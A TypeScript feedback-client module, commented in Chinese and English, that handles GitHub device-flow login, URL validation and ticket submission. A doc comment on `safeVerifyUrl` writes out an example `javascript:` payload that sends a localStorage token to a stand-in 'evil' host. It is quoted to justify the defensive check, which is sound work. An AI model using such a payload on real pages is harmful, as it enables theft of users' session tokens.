/**
 * 插件内反馈：GitHub 登录 + 问题/许愿提交。
 *
 * 浏览器不直接连反馈服务器，原因有两条：
 *  1. 管理页面是 loopback 上的本地服务，直连外部域会被 CSP 与同源策略拦掉；
 *  2. 登录令牌必须留在本机（`settings.feedbackAuth`），页面只拿到"已登录是谁"，
 *     拿不到令牌本身 —— 这样即便页面被注入脚本，也偷不走能冒名提交的凭据。
 *
 * 与 `packages/core/eac-login.ts` 的关系：两者都是 device flow，但那边绑的是
 * EAC 网关（付费通道，要校验 star），这里绑的是反馈收集服务，只有只读身份。
 * 刻意不共用一份实现 —— 共用会让"改反馈服务器"变成"可能弄坏付费通道"。
 *
 * Ported from dsh's `packages/standalone/feedback.mjs`; the routes it calls are
 * the same ones the browser page talks to (`packages/standalone/feedback.tsx`),
 * and `feedback-server.ts` is the collector that answers them.
 *
 * @module pi-extension/packages/standalone/feedback.js
 */

// 新网关没有反馈收集器，旧域名已停用。保留显式 `settings.feedbackUrl`
// 给自建收集器用，但绝不回退旧域名：否则每次提交都只会得到一个误导性的
// 网络错误，而不是"服务已关闭"。
const DEFAULT_BASE = "";
const MAX_TITLE = 120;
const MAX_DETAIL = 8000;
const KINDS = new Set(["bug", "wish"]);

/** 客户端错误：带上状态码，调用方据此区分 401（令牌失效）。 */
const fail = (statusCode: number, message: string) =>
  Object.assign(new Error(message), { statusCode });

/**
 * 只接受 https；允许 loopback http，便于本机自测反馈服务。
 *
 * 返回的是**完整基址**（origin + path），不是 origin：反馈服务挂在反向代理的
 * `/feedback/*` 下，由 Caddy 的 handle_path 剥掉前缀再转给它，所以客户端必须
 * 把这一段带上。早期版本这里 return parsed.origin，把默认地址里的 `/feedback`
 * 丢掉，于是所有请求都打到面板根路径的 `/api/*`（404），登录与提交全部不可用。
 */
function baseOf(settings: () => any): string {
  const raw =
    typeof settings()?.feedbackUrl === "string"
      ? settings().feedbackUrl.trim()
      : "";
  const value = raw || DEFAULT_BASE;
  if (value === "")
    throw fail(
      503,
      "Feedback service closed; set feedbackUrl in settings for self-hosted collector",
    );
  let parsed: URL;
  try {
    parsed = new URL(value);
  } catch {
    throw fail(400, "Invalid feedback server URL");
  }
  const loopback = ["127.0.0.1", "localhost", "[::1]"].includes(parsed.hostname);
  if (parsed.protocol !== "https:" && !(loopback && parsed.protocol === "http:"))
    throw fail(400, "Feedback server must be https (http allowed for local debugging)");
  if (parsed.username || parsed.password)
    throw fail(400, "Feedback server URL cannot contain credentials");
  if (parsed.search || parsed.hash)
    throw fail(400, "Feedback server URL cannot have query string or fragment");
  // 去掉结尾斜杠，拼接时统一补 `/api/...`；路径本身保留。
  return `${parsed.origin}${parsed.pathname}`.replace(/\/+$/, "");
}

/**
 * GitHub device flow 的验证地址，页面可以拿到的那一份。
 *
 * `verifyUrl` 来自反馈服务，随后直接进 `href` 与 `window.open` —— 它是**页面
 * 将要跳转**的地址，未经校验就是一个脚本入口：被攻破或配错的收集端可以回
 * `javascript:fetch('//evil/'+localStorage.token)`，用户在管理页点一下就在
 * 持有管理会话的同源里执行了它。React 19 会把 `javascript:` 的 href 换成抛错
 * 的 URL，伤害被压到一个 href —— 但旁边的 `window.open` 是原生调用，浏览器
 * 认什么协议它就跟着走，而"以后的 React 不再警告"不是防线。
 *
 * 因此只接受 https（本机收集端另允许 loopback http，与 baseOf 同一个例外），
 * 其余一律退回 GitHub 官方验证页而不是让登录失败：看不到验证码的用户没有
 * 任何下一步，而验证码就显示在这个链接旁边。
 *
 * @param value 收集端返回的 verifyUrl
 * @returns 安全的 http(s) 绝对地址
 */
export function safeVerifyUrl(value: unknown): string {
  const fallback = "https://github.com/login/device";
  if (typeof value !== "string" || value === "" || value.length > 2048)
    return fallback;
  let parsed: URL;
  try {
    parsed = new URL(value.trim());
  } catch {
    return fallback;
  }
  if (parsed.username || parsed.password) return fallback;
  const loopback = ["127.0.0.1", "localhost", "[::1]"].includes(
    parsed.hostname,
  );
  if (parsed.protocol !== "https:" && !(loopback && parsed.protocol === "http:"))
    return fallback;
  return parsed.href;
}

async function call(
  url: string,
  init: RequestInit = {},
): Promise<Record<string, any>> {
  let response: Response;
  try {
    response = await fetch(url, {
      ...init,
      headers: { accept: "application/json", ...(init.headers ?? {}) },
      signal: AbortSignal.timeout(20_000),
    });
  } catch {
    throw fail(502, "Feedback server temporarily unreachable, please try again later");
  }
  const body = await response.json().catch(() => null);
  if (!response.ok) {
    // 把服务端的错误码透出去，但不透整段响应体：服务端可能回显请求内容。
    const code =
      typeof body?.error === "string"
        ? body.error.slice(0, 40)
        : `HTTP ${response.status}`;
    // 上游 401 单独标出来：调用方据此清掉本地令牌，否则页面会一直显示"已登录"
    // 而每次提交都失败，用户唯一的出路是自己发现要点退出。
    throw Object.assign(fail(502, `反馈服务器返回错误：${code}`), {
      upstreamStatus: response.status,
    });
  }
  return (body ?? {}) as Record<string, any>;
}

export interface FeedbackIdentity {
  signedIn: boolean;
  login: string;
}

export interface FeedbackStart {
  session: string;
  userCode: string;
  verifyUrl: string;
  expiresIn: number;
}

export interface FeedbackResult {
  id: string;
}

/**
 * 反馈客户端：device flow 登录 + 提交。
 *
 * 令牌只存在调用方的设置里，`status()` 之外没有任何方法把它交出去。
 */
export function createFeedback({
  settings,
  persist,
}: {
  settings: () => any;
  persist: (patch: Record<string, any>) => void;
}) {
  const token = () => {
    const value = settings()?.feedbackAuth;
    return value &&
      typeof value.token === "string" &&
      value.token !== ""
      ? value
      : null;
  };
  return {
    /** 当前登录状态。令牌不出本进程。 */
    status(): FeedbackIdentity {
      const value = token();
      return value
        ? { signedIn: true, login: String(value.login ?? "") }
        : { signedIn: false, login: "" };
    },
    /** 发起 device flow：返回用户码与验证地址，令牌由 poll 收下。 */
    async start(): Promise<FeedbackStart> {
      const base = baseOf(settings);
      const body = await call(`${base}/api/auth/start`, { method: "POST" });
      if (
        typeof body.session !== "string" ||
        typeof body.userCode !== "string"
      )
        throw fail(502, "Feedback server returned unrecognized login response");
      return {
        session: body.session,
        userCode: body.userCode,
        verifyUrl: safeVerifyUrl(body.verifyUrl),
        expiresIn: Number(body.expiresIn) || 900,
      };
    },
    /** 轮询授权结果；成功后把令牌落到本机设置。 */
    async poll(patch: { session?: unknown }) {
      if (typeof patch?.session !== "string" || patch.session.length > 200)
        throw fail(400, "Invalid login session");
      const base = baseOf(settings);
      const body = await call(`${base}/api/auth/poll`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ session: patch.session }),
      });
      if (body.status === "ok") {
        if (typeof body.token !== "string" || body.token === "")
          throw fail(502, "Feedback server did not return login token");
        persist({
          feedbackAuth: {
            token: body.token,
            login: String(body.login ?? ""),
            at: Date.now(),
          },
        });
        return { status: "ok", login: String(body.login ?? "") };
      }
      if (body.status === "pending") return { status: "pending" };
      if (body.status === "expired") return { status: "expired" };
      if (body.status === "denied")
        return { status: "denied", error: String(body.error ?? "") };
      throw fail(502, "Feedback server returned unrecognized login status");
    },
    /** 退出：只清本机令牌。服务端令牌自然过期，不做远端撤销。 */
    signOut(): FeedbackIdentity {
      persist({ feedbackAuth: null });
      return { signedIn: false, login: "" };
    },
    /** 提交一条反馈。没有登录一律拒绝 —— 无法回访的问题单没有价值。 */
    async submit(patch: any): Promise<FeedbackResult> {
      const auth = token();
      if (!auth) throw fail(401, "Please log in with GitHub before submitting feedback");
      const kind = typeof patch?.kind === "string" ? patch.kind : "";
      const title = typeof patch?.title === "string" ? patch.title.trim() : "";
      const detail =
        typeof patch?.detail === "string" ? patch.detail.trim() : "";
      if (!KINDS.has(kind)) throw fail(400, "Please select feedback type");
      if (!title) throw fail(400, "Please enter a title");
      if (title.length > MAX_TITLE)
        throw fail(400, `Title cannot exceed ${MAX_TITLE} characters`);
      if (!detail) throw fail(400, "Please describe the issue or feature you want");
      if (detail.length > MAX_DETAIL)
        throw fail(400, `Detail cannot exceed ${MAX_DETAIL} characters`);
      const base = baseOf(settings);
      let body: Record<string, any>;
      try {
        body = await call(`${base}/api/feedback`, {
          method: "POST",
          headers: {
            "content-type": "application/json",
            authorization: `Bearer ${auth.token}`,
          },
          body: JSON.stringify({
            kind,
            title,
            detail,
            version: String(patch?.version ?? "").slice(0, 64),
            platform: String(patch?.platform ?? "").slice(0, 64),
            page: String(patch?.page ?? "").slice(0, 64),
          }),
        });
      } catch (error: any) {
        // 服务端说这个令牌不认（重启丢了内存会话、或 7 天到期）：清掉本地令牌，
        // 让页面回到"未登录"，用户下一次点击就会重新走 device flow，而不是对着
        // 一个永远失败的提交按钮。
        if (error?.upstreamStatus === 401) {
          persist({ feedbackAuth: null });
          throw fail(401, "Feedback login expired, please log in with GitHub again.");
        }
        throw error;
      }
      // 没有单号就等于没落盘：代理回的 200 HTML 错误页也会走到这里，那时若照样
      // 回一个空单号，页面会显示"已提交，单号 "并清空正文，用户既丢了文字也没有凭证。
      if (typeof body.id !== "string" || body.id === "")
        throw fail(502, "Feedback server did not return ticket number, please try again later");
      return { id: body.id };
    },
  };
}